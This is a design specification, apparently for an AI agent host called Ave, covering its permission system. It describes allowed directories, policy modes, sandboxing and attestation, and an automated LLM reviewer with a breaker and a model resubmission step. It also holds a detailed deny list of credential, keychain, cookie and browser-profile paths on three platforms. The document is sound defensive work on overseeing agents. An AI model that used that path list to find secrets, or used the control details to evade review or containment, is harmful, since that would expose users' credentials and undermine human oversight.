  `declare`/`typeset`/`local`, `let`, `((…))`, `select`, `coproc`), a glob
  with parentheses (zsh glob qualifiers such as `*(e:'cmd':)` and `*(+cmd)`
  run code), and a command name taken from a variable;
- an incomplete construct.

The card shows the exact command. It names by code point each character that
can look like another
([terminal-command-lookalikes.ts](../../src/shared/terminal-command-lookalikes.ts)).
That covers a non-ASCII character that is not a letter, fullwidth and
halfwidth forms, and the letters of a word that mixes scripts the way no
writing system does, such as Latin with Cyrillic or Greek. This follows the
"highly restrictive" mixed-script level of Unicode TS #39. A word in a single
script, such as a Korean filename, gets no warning.

Within the script mixes that are allowed, some characters still pass for ASCII
or for each other, and the card names these too:

- standalone Hangul jamo, such as U+3161 for a dash or U+3163 for `l` or `|`;
  a Korean word is written in syllables, so these are named wherever they
  appear;
- a short list of one- and two-stroke Han and kana characters drawn from the
  TS #39 confusables, such as U+4E00, U+4E28, U+53E3 and U+30A8. These are
  named only in a word that also holds ASCII letters or digits, or that is
  made of nothing else. Inside ordinary Chinese or Japanese words they are
  not flagged.

The card also notes when the terminal's directory is outside the allowed
folders. The host seals that directory as the allowed-directory check compares
it: symlinks resolved, and case folded where the file system folds case. The
card can therefore compare it with the allowed folders as plain strings.

## Default Allowed Roots

Layer 1 seeds its allow-list from the project root, the application data root
(`aveHome()`) and the application scratch directory, as
[allowed-directories.ts](../../src/permissions/allowed-directories.ts)
computes them. The scratch directory
([ave-scratch.ts](../../src/shared/ave-scratch.ts)) is `ave-scratch-<uid>`
under the platform temp root: boot creates it with `0o700`, and it is offered —
to the model in the environment block of the system prompt as
`scratchDirectory`, and to the allow-list — only while it still verifies as a
real directory (not a symlink) that this account owns and no other account can
read. The check is a per-call `lstat` at each offer, not a guarantee across the
gap to the write itself. The name is keyed by uid and a digest of the
application home, so an isolated `AVE_HOME` gets its own scratch directory.
At exit, boot removes it only while it is still empty, with a non-recursive
`rmdir`; anything left in it stays. A
directory another local account planted first under a shared `/tmp` fails the
check and is reported at boot; the prompt then says no scratch directory is
available, and nothing substitutes the temp root for it. The rule classifier
does not treat depth below the verified scratch root as a signal, so a staged
build tree there is graded like any other scratch write. The platform temp roots themselves are not a Layer 1 default; the
conversation loop adds them to its per-turn base set
([base-allowed-directories.ts](../../src/permissions/base-allowed-directories.ts)),
where the world-writable `/tmp` tradeoff is stated. Protected credential/control
paths retain their admission or forced-floor behavior, and `permissions.additionalDirectories`
extends the list rather than replacing it.

Ambient caches and debug directories follow Ave's configured write grants,
symlink resolution and sensitive-path floors. Each confined extension
receives its own temporary directory. The Linux shell backend can expose a
host temporary root when it is covered by a write grant.

## Saved-Session Reads

Tool policy permits reads of the configured primary session store and denies
write and delete effects. Its root comes from
[sessionStorePath](../../src/shared/session-store-path.ts) under the application
data root resolved by `aveHome()`; `AVE_HOME` relocation applies to storage and
read policy together. This grants no access to another session-store namespace,
credentials, audit or routine state.

The per-turn environment context publishes the exact application root and
primary session-store path as JSON through the same path helpers. These are
operational tool inputs; audit path redaction does not apply to them. The model
uses the absolute store path with `list_files` and `read_file` rather than
inferring it from a shell's temporary HOME. Publishing a path does not grant
access or change shell expansion and permission checks.

[sensitive-paths.ts](../../src/permissions/sensitive-paths.ts) owns the namespace
classification and canonical-path checks. Supported file reads and shell
commands with proven read effects can reach this root even when ordinary reads
are confined to working directories. A linked session root or an escaping path
cannot widen that grant, and other sensitive-path rules still apply inside it.
Only the builtin shell wrapper receives that root through
`getBuiltinShellSessionReadPolicy` in
[os-sandbox.ts](../../src/permissions/os-sandbox.ts). The global read-deny
floor still protects sessions from confined plugin, MCP and terminal processes.
The builtin projection retains other sensitive paths, nested exclusions and
trusted custom read denies; a conflicting protected ancestor suppresses the
session grant. `getBuiltinShellReadPolicy` composes broad invocation reads for
both shell dialects without denying the real home as a whole. The protected
floor that stands in for a whole-home deny is the anchored row set of
`SENSITIVE_PATH_ENTRIES` in
[sensitive-paths.ts](../../src/permissions/sensitive-paths.ts); the host guard
and every OS sandbox wrap project the same rows, so each one is denied on macOS,
Linux and Windows. Besides SSH, cloud, git and package-manager credentials and
shell histories, the floor covers keychains and keyrings
(`~/Library/Keychains`, `~/.local/share/keyrings`, `~/.local/share/kwalletd`),
password managers (`~/.password-store`, `~/.config/op`, and the 1Password 7/8
group containers `~/Library/Group Containers/2BUA8C4S2C.com.{agilebits,1password}`),
the macOS cookie jar (`~/Library/Cookies`), the Safari container
(`~/Library/Containers/com.apple.Safari`), Thunderbird profiles
(`~/Library/Thunderbird`, `~/.thunderbird`, `%APPDATA%\Thunderbird`) and whole
browser profile roots. On macOS these are the `Google` vendor parent under
`~/Library/Application Support` (every Chrome channel, so a new channel is
covered too), Edge and its Beta/Dev/Canary channels, Brave, Chromium, Arc,
Vivaldi, Opera, Opera GX and Firefox. On Linux they are `~/.mozilla`,
`~/.config/<browser>` including the `google-chrome-beta`/`-unstable` and
`microsoft-edge-beta`/`-dev` channels, the snap homes
`~/snap/{firefox,chromium,brave,thunderbird}` and the Flatpak homes under
`~/.var/app` for Firefox, Chromium, Chrome, Brave, Edge and Thunderbird. On
Windows they are `%LOCALAPPDATA%\<vendor>\User Data` including Chrome
Beta/Dev/SxS and Edge Beta/Dev/SxS, `%APPDATA%\Opera Software` and
`%APPDATA%\Mozilla\Firefox\Profiles`, beside the Windows Credential
Manager, DPAPI, Crypto and Vault rows. Firefox and Linux Chromium profiles keep
their decrypting key (`key4.db`, the `Local State` key) beside the store. The
macOS keychain databases are encrypted under the login password instead; they
are rows for parity with main, whose builtin shell denies the whole real HOME.
The earlier Keychains/Cookies exclusion was written under that whole-home deny,
and keeping it without the deny would leave them more exposed than on main.
As on main, keychain-backed credential helpers fail inside the sandboxed shell:
git `osxkeychain`, `security`, docker credential helpers, the 1Password `op`
CLI, `pass`, and keychain-based `codesign`. They still work in an approved
unsandboxed run. The `Google` parent also hides the other Google app data
there (for example Android Studio settings and GoogleUpdater) from sandboxed
commands.
A floored read fails visibly with the native permission error. Read candidates
cannot reopen another protected deny; write
grants and the sensitive write-deny floor remain intact.
Removing a read-deny pattern alone
does not establish this contract: both the file gates and actual sandboxed reads
must enforce the same boundary. Structured transfers retain their write-effect
checks on both endpoints.

## Structured File Transfers

`copy_path` declares `sourcePath` and `destinationPath`; `extract_archive` declares `archivePath` and `destinationPath`. Both tools are builtin writes, and both endpoint fields are declared in `pathFields`. The executor resolves these paths for the existing scope checks and write approval. Approval reuse is bound to the semantic operation and both resolved paths.

At execution, [file-access-policy.ts](../../src/tools/file-access-policy.ts) applies the existing FileTool gate with a write effect to both endpoints and every reached child. A transfer's source therefore remains confined to the invocation's admitted `cwd` and extra allowed directories even when ordinary reads are unfenced. Sensitive-path checks, canonical resolution and existing path grants retain their usual authority. Outside requests use the existing approval route; the tools do not grant themselves access or widen the roots. Allow mode does not bypass these checks.

The [structured transfer contract](architecture.md#structured-file-transfers) defines the absent exact destination, ownership, supported entries and cleanup limits. These tools add no shell exemption: recursive shell copying, archive creation and shell extraction remain denied. Guidance can recommend `copy_path` for supported copying or `extract_archive` for tar/gzip extraction; ZIP extraction and archive creation remain unavailable.

When the host Bash path check refuses a recursive `cp` (including `-r`, `-R` and `-a`), the executor returns its `copy_path` guidance before asking for approval. Approval cannot make this copy run. Ordinary copies and the disposable container's existing traversal rules are unchanged.

## Policy Modes

| Stored ID | Display name | Behavior |
| --- | --- | --- |
| `strict` | Default / 기본 | New-install default. In a chat turn the user sent, ordinary reads, eligible checkpoint-backed project writes and safe confined shells pass, as in Codex workspace-write (owner decision 2026-12-11). Headless runs keep proven read-only shells and saved project grants only. Secret reads, network, outside writes, host shells and non-read-only MCP tools ask. |
| `auto` | auto | Default behavior, also for headless runs, plus automatic review for ordinary requests that would ask. LOW/MEDIUM allow; on HIGH the model chooses first, as the [decision tree](permission-decision-tree.md#cards-and-answers) says; error, abort or breaker fallback use a normal card. |
| `allow` | Allow / 허용 | Allows ordinary requests; admission denies, explicit deny rules and forced one-shot floors remain authoritative. Safe mutating confined shells retain the sandbox-auto outcome. |

Owner decision 2026-12-11 ("3개로 합치기") merged Allow writes (stored `default`) into Default. The permissions file reader turns a stored `default` into `strict`, and boot writes `strict` back once; a pending mode-change journal migrates the same way. Any other unknown stored mode is refused as a corrupt policy file. `/permission mode`, the settings channel and the app-control `permission.set-mode` command refuse `default` as an unknown mode. Former Allow writes users lose unattended contained writes: without a person, Default contains only proven read-only shells and writes only under a saved project grant, and routine turns ask for in-folder work. The complete matrix and precedence live in the [decision tree](permission-decision-tree.md#who-asks-when). A verified local read may pass on an attended ordinary host route before mode. The usual mode applies when native proof is unavailable.

### Project file writes

Owner decision 2026-10-29 makes reversible project edits the lowest-friction
file-tool tier. The comparison motivating the decision is that agent hosts pair
in-workspace edits with recovery while reserving separate consent for external
writes and protecting control files in every mode. Ave uses its per-turn code
checkpoints and `restoreCodeCheckpoint` for that recovery boundary. A refused automatic
mutation preserves earlier before-images and blocks further automatic writes
in that active turn, so a retry returns to the ordinary approval route.

In default and auto-review modes, a builtin file-tool write is allowed without
an approval card only when every touched lexical and canonical path is inside
the session cwd or a configured `additionalDirectories` root, and the write's
code checkpoint is available. Application home, temporary roots and scratch
roots do not become project roots through the broader allowed-directory list;
existing scratch auto-approval remains separate. Move and regular-file copy
operations must cover both endpoints. A regular-file copy can use
checkpoint-backed allowance when its source is a single-link regular
file within the checkpoint size limit and both endpoints are in the project.
Directory copy and archive extraction keep the ordinary approval route and
their existing source-path, entry and transfer checks. They can
create directory trees, but the code checkpoint ledger restores regular files
and has no safe directory-tree ownership contract for removing created
directories without removing unrelated later files. Their transfer journal does
not supply that rewind contract.

A checkpoint-backed project write runs in Auto as in Default, without scope
review (owner answer 2027-01-01). Where a write does reach the reviewer, review
uses a masked summary retaining both ends within 500 characters. A restriction
in the omitted middle may be lost.

An unavailable checkpoint does not itself force a human card: it leaves the
ordinary default-mode approval and auto-review reviewer routing unchanged.
Other mandatory floors can still require explicit human approval. Sessions
with persistence disabled have no durable checkpoint turn and use that ordinary
route. What a helper of a conversation may edit is in the
[decision tree](permission-decision-tree.md#helpers). A live child invalidates its parent's active turn
because concurrent child writes have no coordinated before-images; that turn
remains unavailable after the child exits, while a fresh parent turn can regain
checkpoint eligibility. Brokered writes gain no new checkpoint-based allowance; a write over the
owner's remote connection has the same answer as one here. Explicit grants keep their existing authority after
all mandatory floors; being inside the project alone supplies no transfer grant.

Availability preflight checks storage and file metadata and size bounds without
reading target contents or hydrating saved images. The mutation boundary
captures and validates before-images. Automatically allowed execution also
re-resolves canonical paths against the project roots, failing if a parent
symlink swap has moved a target outside those roots.

This category rule runs after credential-store admission denial, explicit deny and ask
rules, corrupt-store handling, authenticated remote session binding, the scoped
Edit protected-control-path and project-escape floors, staged/overlay origin
checks. Checkpoint eligibility does not replace admission or forced one-shot gates.
Strict mode allows these writes only in chat turns the user sent and in the sub-agents that work for the conversation; routine turns ask (owner decisions 2026-12-11 and 2026-12-25); ordinary reads remain allowed. Headless requests
that resolve to allow or sandbox-auto can run; only a required human card denies.

For an ordinary write outside the project, the directory approval card also
approves that invocation, avoiding a second category-level card for the same
write. A directory grant never replaces a later mandatory floor.
Choosing the lasting folder grant adds it to configured `additionalDirectories`
and therefore to the project roots. The card explains that eligible later file
writes there no longer ask in default and auto-review modes; mandatory floors
and checkpoint eligibility still apply.

Path-scoped remembered approvals for builtin `write_file`, `edit_file`,
`multi_edit` and `apply_patch` share one text-write identity. The approval card
names all four operations for a single-path scope. A single-path patch that
creates or edits a file shares that file's scope; a patch containing a deletion
has a separate memory identity and cannot reuse a text-edit approval. A
multi-path patch retains a tool-specific identity bound to
the exact sorted set of touched paths. Its card names only `apply_patch`. Other sources
and other tools retain their own memory identities. Reuse still requires the
existing risk check and re-prompts on escalation.

Ordinary secret reads, including `.env`, `.env.local` and `.env.production`,
use the mode/rule decision; secret writes follow ordinary file-write rules.
Host encryption keys, credential databases and cookie/token stores remain
admission-denied because raw access bypasses the host credential-use protocol. The exact template names `.env.example`, `.env.sample`,
`.env.template` and `.env.dist` are excluded from the environment-file
sensitive set for reads and writes; other sensitive rules still apply. Existing
read-before-write observation and unchanged-since-read hash checks remain
mandatory. A stale observation instructs the agent to re-read the file.

The shared literal-body extractor retains bounded inspection of supported executable forms. It does not treat every string argument or script block as a new command, and screening is not expanded with more wrapper names. Its upload signal feeds ordinary permission handling, not a forced floor. Actual credential-store access and protected mutations retain their independent admission and path checks. Computed opaque code remains outside this literal proof. Network authority is enforced on actual connection requests by the sandbox egress proxy and its configured destination policy, rather than inferred from command text. A non-sandboxed host shell in Allow can run wrapped or opaque uploads.

For confined shell invocations, unproven, destructive or upload evidence uses the ordinary mode/human route unless it establishes a separate forced floor from the decision tree. Critical deletion, project escape and mutations of protected control paths remain forced one-shot requests, without reviewer or remembered-grant reuse. Protected-path reads use the ordinary read or secret-read decision; the protected-path floor applies only to writes, creation and deletion, including shell commands proven to perform those effects. Host or escalated execution uses the ordinary mode/human route and may offer prefix rules.

The shell evidence collector owns a shared implicit-target table for repository mutations, including configuration, remotes, refs and hooks. An implicit control write remains protected when the control directory is relocated. Explicit file targets still enter the same lexical/canonical path checks. A write operand with an unresolved variable, command substitution or glob may name a protected target and therefore supplies a forced protected-path floor. This concerns write targets, not arbitrary opaque program text or read operands. The deterministic exception uses the actual host-prepared environment; a manual terminal or guest route cannot borrow the controller process environment. A fully proven ordinary target follows the normal write policy, while unrelated parser or program uncertainty remains restrictive.

For a [literal project transfer in Bash](permission-decision-tree.md), the ban on a reusable `cp` or `mv` rule alone does not make a single isolated invocation destructive. The host checks every source and the destination in their lexical, canonical and runtime spellings, including protected reads. This exception applies only in the person's own attended chat, at this computer or over their remote connection. It leaves the saved-rule check, direct destructive evidence and launch restrictions intact.

## Foreground And Headless Behavior

Foreground requests use the bottom-floating, non-modal approval dock. The host binds the answer to the exact live request, registered app surface and principal. Normal cards offer once/session/always/folder/prefix choices only where the request permits them. Forced cards offer this invocation only, except where the [decision tree](permission-decision-tree.md#cards-and-answers) lists a longer answer.

A card with a person there waits as `permissions.unansweredCardCloseMinutes` says: 1, 5 or 10 minutes, or 0 for never, the default. The approval gate and the question gate read that one value when a card opens, and a command's clock reads it when the command starts; closing unanswered denies that one call. An owner-away turn with an app approval surface is not headless. Its card waits as the same value says; when it closes unanswered the request is denied and the model is told that nobody can approve it. The former `permissions.ownerAwayAutoSkipMinutes` is read once from a saved file and carried over to the nearest choice (0 and more than 10 minutes to never), then written no more. Closing is never approval.

True headless execution has no eligible human approver. Explicit ask rules and forced floors deny before review. A matching ask rule reaches a human directly when attended and can be answered once or for its exact subject in the acting conversation. Headless ordinary host commands require a current saved allow and live launch binding, with the same Git exception in Allow mode. Other requests that reach eligible Auto review still deny when a human decision is required. A no-approver or configured auto-skip denial tells the model: **Nobody can approve this request; do not retry.** Host-created turn provenance remains unforgeable and cannot be inherited by a later remote turn.

There is no deferred approval queue. Recently denied stores bounded, DLP-redacted summaries, never raw executable arguments or grants. Legacy `deferred-queue.jsonl` does not authorize anything. A reconstructable entry can be manually rerun with the user as approver: it starts admission again and requires a fresh card, skipping remembered approvals and reviewer automation. The replay retains the original session and turn origin, including other-principal restrictions; the human click adds one-time manual consent without changing the original principal. Bounded live callbacks are one-use and do not survive restart. A persisted non-executable reference may instead resolve the original call from its existing saved transcript after restart; the denial record stores tool-use identity, input/root digests and validated origin metadata, not a second copy of executable arguments. The [replay resolver](../../src/permissions/reviewer/recently-denied-replay.ts) requires one matching call, unchanged project-root identity and input digest, matching tool/source/provider identity, and validation against the current tool schema without coercion. Missing, ambiguous, changed or invalid references, including legacy references without required provenance, make rerun unavailable. A stored denial or digest never becomes permission.

Cancellation and host-owned expiry remain distinct from a human refusal. Approval outcome reasons propagate to tool/directory results and audit; changing approval waiting does not change execution ceilings.

### Headless operator container attestation

A Linux one-shot launch may name an operator-produced attestation with
`--exec-operator-attestation=<absolute-path>`. An explicit attestation is
verified before the service graph, model connection, or installed plugins
start. Absence preserves the ordinary headless behavior. The option is invalid
without `--exec`, with `--set-secret`, or on a non-Linux host.

The JSON document is limited to 64 KiB, rejects duplicate and unknown members,
and has these exact top-level fields: `version`, `audience`, `keyId`,
`issuedAt`, `notBefore`, `expiresAt`, `claims`, and `signature`. Version is
`ave-operator-container-attestation/v1`; audience is `ave-headless-exec`.
The host opens one regular-file descriptor and bounds the read to 64 KiB plus
one rejection byte, so a metadata race cannot cause an unbounded read. The
validity window is at most five minutes. `signature` is an Ed25519 signature
over the canonical JSON encoding of the other seven fields: object keys are
sorted recursively by UTF-16 code units, arrays retain their input order,
strings and the schema's safe integers use `JSON.stringify` encoding, and the
result is signed as UTF-8 bytes.

`keyId` selects only
`/etc/ave/operator-trust.d/<keyId>.pub`. The document cannot carry a public
key. The trust directory must resolve to that fixed canonical path, be owned by
root, exclude group and other writes, and reside on a read-only mount. The host
opens the directory and PEM public-key file without following their final path
components, resolves the opened descriptors through `/proc/self/fd`, and
requires both descriptors to identify the same read-only mount. It obtains
metadata and bytes from that one opened key descriptor. The key must resolve
within the directory, be root-owned, have no write bits, and contain an Ed25519
public key. Tests may inject a different root into the non-authoritative
verifier, but the production issuer cannot select one from the command line or
environment.

The signed `claims` object contains exact fields for:

- operator-established `disposable`, `noHostMounts`, `noHostNamespaces`, and
  `noInheritedSecrets` assertions, all set to true;
- the current mount, PID, network, IPC, UTS, cgroup, and user namespace links;
- the cgroup v2 membership path and finite `memory.max`, `pids.max`, and
  `cpu.max` values, read through descriptors on one read-only cgroup v2 mount;
- a normalized mount-info digest and normalized root-mount tuple;
- the boot ID, PID, and `/proc/self/stat` start-time ticks;
- the normalized `uid_map` and `gid_map`, each fixed to the full host identity
  mapping `0 0 4294967295`;
- all four real/effective/saved/filesystem user IDs plus `NoNewPrivs`, `Seccomp`,
  `CapInh`, `CapPrm`, `CapEff`, `CapBnd`, and `CapAmb` from `/proc/self/status`.

The verifier reads those facts from the current process and requires an exact
match after signature verification. `NoNewPrivs=1`, seccomp filter mode,
non-root real, effective, saved, and filesystem user IDs, full host identity
maps, and finite resource limits are mandatory. Every signed capability set
must exclude
`CHOWN`, `DAC_OVERRIDE`, `FOWNER`, `SETGID`, `SETUID`, `SYS_ADMIN`,
`SYS_PTRACE`, `SYS_MODULE`, `SYS_RAWIO`, `NET_ADMIN`, `BPF`, `PERFMON`, and
`CHECKPOINT_RESTORE`; other signed bits remain visible to later policy rather
than being rejected implicitly. The membership path is interpreted relative to
the cgroup namespace root; the host does not compare it with mountinfo's
host-relative cgroup root. It opens the membership directory and each limit
file, then rejects any descriptor whose mount ID differs from the selected
cgroup v2 mount or whose kernel filesystem type is not cgroup v2.

The verifier resolves `/proc/self` once to `/proc/<pid>` and uses only that
numeric path for process observations. The process files `mountinfo`, `cgroup`,
`status`, `stat`, `uid_map`, and `gid_map` must be opened on the procfs mount
covering that numeric directory; namespace and `fdinfo` paths must use that same
mount rather than a nested proc bind. Independent `statfs` checks require the
kernel's procfs magic before mount-table contents are trusted. The boot ID may
reside on another procfs submount. These checks and the host identity maps stop
an unprivileged user namespace from substituting a namespace-local UID-0 trust
root. A privileged host administrator remains inside the operator trust
boundary. The signed mount digest exposes the remaining procfs view to the
operator.

The signer must run outside the attested process's namespaces, keep its private
key unavailable to the process, and observe the exact target PID from the host
side after creation. It must independently establish the no-host-mounts,
no-host-namespaces, no-inherited-secrets, disposable-lifecycle, and limit
claims. The signer also owns termination and disposal enforcement. The host
verifier cannot derive those host-relative properties from inside the
container.

Successful production verification issues a frozen, host-owned capability
tracked by weak identity. Injectable verification used by tests returns only
inert evidence and cannot invoke the private capability issuer. Public and
audit projections contain only an ID, generation, expiry, fingerprints, the
four boolean isolation assertions, and resource limits. They contain no
signature, public-key bytes, process fields, namespace links, paths, or mount
inventory. The signed v1 expiry remains an authority deadline: production
checks it before publication, at every acquire, again after the asynchronous
process/confinement observation, and synchronously when a one-shot lease is
consumed. Every acquire also re-reads and matches the exact process identity,
namespaces, cgroup, mounts, status and limits. A long-lived operator must obtain
a newly signed attestation; renewal semantics must use an explicit new contract
if they differ from v1. Each
grant-minting acquire returns a nominal lease bound to that exact capability
generation, and execution-grant issuance consumes the lease once. A forged,
replayed, or stale lease cannot mint a grant. Controller termination revokes
the in-memory capability and all leases; attested-process termination changes
the observed process identity and makes the next acquire fail. These lifecycle
events and the signed expiry are the v1 revocation boundaries.
The grant-minting acquire runs after asynchronous PreToolUse hooks, plugin
admission, and rate checks. The handler receives the grant at the final effect boundary, with no intervening await that could make
the observed confinement stale before dispatch.

The execution router consumes this capability only for builtin shell work in
the same attested Linux one-shot. The capability does not itself authorize a
tool,
skip structural command checks, alter reviewer outcomes, or make a non-attested
process disposable. The v1 profile remains strict: the four isolation claims,
including no host mounts and no inherited secrets, are all mandatory. Workloads
that need a bounded artifact mount or a different capability set require a
separately specified profile/version and cannot weaken v1 by convention.
The benchmark Docker `main` process therefore uses the separate broker contract
below rather than presenting itself as this attested process.

### Host-native workload broker

The brokered Linux route keeps the Ave controller, controller profile,
encrypted provider secret, external key, broker credential, receipts and logs
on the host. Harbor's incoming mounts and persistent controller environment are
discarded. Task files and role logs cross later through Docker copy; `main`
receives no host bind, Docker socket, capability file, Unix socket, receipt or
controller environment.

The environment binds the route to exactly one Docker Compose service
`main` container. The published workload identity contains the 64-hex container
ID, `sha256:` image ID, fresh generation, boundary fingerprint, guest cwd and
guest HOME. The broker's host-only binding additionally pins Docker `StartedAt`,
the trial ID and Compose project/service/container-number labels. Startup
rejects effective Compose configuration with host binds,
devices, device rules, `cap_add`, Compose secrets/configs, privileged mode,
host PID/IPC/UTS/network/user namespaces or controller transport environment.
Before every effect, the broker rechecks the exact container and image,
`StartedAt`, labels, running state, no binds or devices, private cgroup
namespace, finite memory/swap/PID limits, `no-new-privileges`, non-host
namespaces and no-restart policy. It also pins the container's cgroup-v2
`memory.events` device/inode and `memory.max`.

The host publishes `ave-workload-broker-capability/v1` only after Docker event
monitoring and identity evidence are live. The document contains the absolute
socket path, a random bearer token of at least 32 bytes, UTC expiry, exact
workload identity, ordered allowed operations and request/response byte limits.
It is one owner-owned mode `0400` regular file in a host-only mode `0700`
control directory. The socket is mode `0600` in a separate owner-owned mode
`0700` directory. Ave rejects symlinks, changed inode metadata, wrong owners or
modes, an unbound socket path, expiry and handshake field/order mismatches before
constructing host services. The capability read holds its real parent directory
open and rechecks both the directory and file path bindings before accepting the
document. It repeats the exact handshake before every operation.

Only host-created builtin Bash and canonical file-tool instances can receive
broker grants. Canonical file operations are `read`, binary read, list, glob,
grep, write, edit, patch, move, copy, extract and delete. Background Bash start,
read and kill retain the same broker capability and session ownership. A plugin
or MCP tool that copies a builtin name or schema is not canonical and receives
no grant. Once broker mode is active, missing or invalid authority returns a
typed broker error and never calls a host shell, host path resolver or local
file implementation.

Foreground and background shell terminals use the closed statuses `exited`,
`signaled`, `timed-out`, `cancelled`, `oom-killed`, `transport-failed` and
`cleanup-unproven`. A terminal result carries exit code, signal, timeout and
cancellation flags, cgroup OOM delta, `ownedResourcesZero` and the hash-chained
receipt digest. `oom-killed` requires an increased cgroup-v2 OOM counter; exit
137 or `SIGKILL` alone is insufficient. Timeout, cancellation, transport
failure or unproven identity triggers fail-closed removal when the broker cannot
otherwise prove the Docker exec is gone. `cleanup-unproven` is the only terminal
status allowed to report `ownedResourcesZero=false`.

The host controller runs under a separate Linux child subreaper. After the turn,
the supervisor terminates and reaps the controller process group and adopted
descendants, and publishes its own zero-resource receipt. Broker release then
stops accepting requests, proves that broker-owned exec handles are zero,
removes the bearer capability and socket, and records `broker_released` while
retaining the exact running `main` container for the shared verifier. If that
proof fails, the broker removes `main` and verification is suppressed. Final
environment teardown force-removes the exact container, proves its absence,
records `cleanup_completed` and `broker_stopped`, and then removes remaining
Compose resources. These receipts validate lifecycle ownership; they do not
claim a benchmark score or task correctness.

## Automated Judge Chain

With a user request, scope review also asks whether the action or target violates
a stated restriction. An explicit conflict takes precedence as HIGH even when
the same response describes a reversible effect. A model that identifies
a recoverable data write or an idempotent request to a trusted destination supplies
evidence of at least MEDIUM risk in the corresponding category. The trace retains
its raw rating separately. A missing, unknown or mismatched effect leaves the
ordinary composition intact. A higher assessment or host rule always wins.

The [decision tree](permission-decision-tree.md) owns reviewer eligibility and outcome routing. General risk review runs only in global auto mode for ordinary requests that require assessment; protected floors never reach it. User-owned surface Auto instead uses the separate logical-only review described in [surface choices](#user-owned-surface-choices), independently of global mode. LOW/MEDIUM allow. A completed HIGH judgment enters the model choice below when the request has a sealed resumable anchor. An unavailable provider, malformed output, timeout, live abort or open breaker goes directly to a normal card; without a human, that fallback denies and includes the no-retry message. A corrupt policy store is an admission denial before review.

Reviewer configuration accepts only `llm` and `disabled`. Disabled means unavailable, never a synthetic LOW verdict: reviewer-bound requests in auto use a normal card, and without a human they deny with no-retry guidance. Choosing disabled during fault repair grants no execution authority. A persisted unsupported reviewer mode reports `reviewer-mode-invalid` without rewriting the file or discarding valid directories and unrelated settings. Automatic review remains unavailable; a placeholder value is not a selected reviewer mode or an execution grant. Permissions settings shows the fault and lets the user explicitly choose `llm` or `disabled` with one action. Explicit recovery changes only the reviewer setting. If reconnecting then fails, that explicit supported choice remains saved, the UI reloads the actual setting and keeps the reconnect error visible, and automatic review remains unavailable until the runtime reconnects. Existing valid settings still use the normal rollback behavior on refresh failure. There is no silent migration or extra tool-approval step for this settings repair. The judge settings and transport contract remains in the [judge design](../design/permissions-always-allow-and-judge.md#p2-judge-slot). Configuration and shadow observations cannot override this permission contract. Shadow stages do not grant authority or count breaker denials. Explicit model selections do not silently switch providers; unset reviewer selection follows the active chat model. Invalid settings writes fail before persistence and valid writes preserve unrelated settings, with compare-and-swap rollback on refresh failure. The judge subtree remains user-only configuration under the protected-path floor.

Review requires a host-created invocation identity and conversation/task identity. The host supplies normalized input and host policy facts; external projections are DLP-redacted. Tool results are not review instructions. The app logger records the final outcome, invocation identity and fallback category. Review cannot persist a rule.

The breaker counts one denial per request after its model choice resolves, rather than counting both the first and repeated HIGH assessments. Errors, aborted assessments and shadow observations do not count: three consecutive denials or twenty total denials send subsequent reviewer-bound requests in that turn to normal human cards. In headless execution those human fallbacks deny. Rule allows, remembered grants, ordinary reads, sandbox-auto and checkpoint-backed project writes retain their earlier pipeline outcomes. An allowed assessment resets only the consecutive count. Human consent does not reopen reviewer automation during that turn; a fresh turn resets the breaker. Parent/child identity, settings refresh and shadow observation must not reset or double-count the active turn.

Stored reviewer modes other than `llm` or `disabled` are recoverable settings faults. The application still starts and preserves readable directories and unrelated settings. Review stays unavailable, including cached and custom-judge paths; reviewer-bound requests use the error edge to a normal card, or no-retry denial without a human. The permissions settings tab exposes explicit mode repair. An unrelated settings save cannot silently repair the invalid reviewer value.

### Reviewer denial and model choice

A completed general-risk HIGH judgment returns a denial with exactly three choices through the existing `permission_rationale` tool. This handoff grants no execution authority. It applies to ordinary auto requests, including host-shell execution and sandbox escalation; deny and forced one-shot outcomes never enter it. User-owned surface Auto retains its separate logical-only review and normal-card fallback.

- `accept`: deny the call without opening a card; the model continues without it.
- `resubmit`: once per request, supply a `rationale` and `userQuote`. The host requires at least three words and twelve characters after trimming, and verifies the exact unchanged quote at whitespace/punctuation or message-edge boundaries in a native user turn of the same session. Model text, tool output and quotes from another session are not evidence. The host attaches the verified quote and its own target-path, sandbox, checkpoint/reversibility and change-scope facts. The reviewer labels the model rationale as an untrusted claim and re-judges once. LOW/MEDIUM allows; reported scope-alignment metadata does not add a second approval threshold; a second HIGH, missing or unverifiable quote, or another resubmission request goes to a normal card.
- `ask_user`: open a normal card. With no human approver, deny with the no-retry message.

Model choice is offered only to requests with a sealed resumable anchor. Already-running nested plugin effects and egress requests without that anchor retain the normal-card fallback; headless fallback denies with the no-retry message. This does not introduce continuations or replay of earlier effects.

Only original native user text is citation evidence. Generated summaries, tool/model text, injected guidance, child reports and unsigned restored role labels cannot supply a verified quote. The host keeps that evidence separate from prompt augmentation and binds it to the exact session and live native row. Removed or rolled-back rows lose citation authority; generated compaction summaries and unsigned restored copies cannot recreate it. The host checks live context before review and again after its asynchronous result; a changed or removed context goes to the normal card.

A published human card follows the ordinary waiting policy, the person's one setting for an unanswered card. Model-response expiry remains strict; waiting for a person cannot reopen the model round. A fresh authenticated answer and current action, session and policy checks remain necessary before execution. Aborting or closing the session revokes pending execution authority.

The host supplies the complete ordered native-user context for this session snapshot, including duplicate turns and later revocations, and identifies the most recent complete turn containing the quote. Exact matching happens before DLP redaction. The entire canonical-JSON user-turn array must fit a 16 KiB UTF-8 evidence budget; the host neither truncates it nor substitutes an older matching turn. Missing or oversized evidence goes to the normal card. Reviewer transport redacts the quote, user context and sealed arguments. The re-judgment applies the same general risk levels as the initial review: user intent does not erase concrete risk, and scope alignment is explanatory metadata. This is separate from the logical-only user-owned surface check.

Reviewer errors and an open breaker bypass the model choice and go directly to the normal card. The original sealed action and host-created request/session identity remain bound throughout the handoff. The one-resubmission limit belongs to that request: a distinct tool-use request in the same user turn has its own choice, while replay or mutation of an existing request cannot obtain another round. The choice cannot authorize a different command or weaken execution-time confinement. A repeated assessment does not create a second breaker denial for the same request. A final model-choice denial enters Recently denied through the original invocation’s denial writer; the initial HIGH, an allowed re-judgment and cancellation do not create a denied entry.

### Approval delivery and execution binding

Only a registered application window's exact main frame can answer its currently delivered card. Subframes, webviews, plugin origins and unrelated app windows cannot mint consent. The explicit approval-owner registry controls delivery through attachment, adoption, detachment and parent links; ownership is never inferred from focus or persisted ancestry. User-driven attachment may transfer delivery. An app renderer remains part of the application's trust level; delivery binding does not defend against a compromised app renderer.

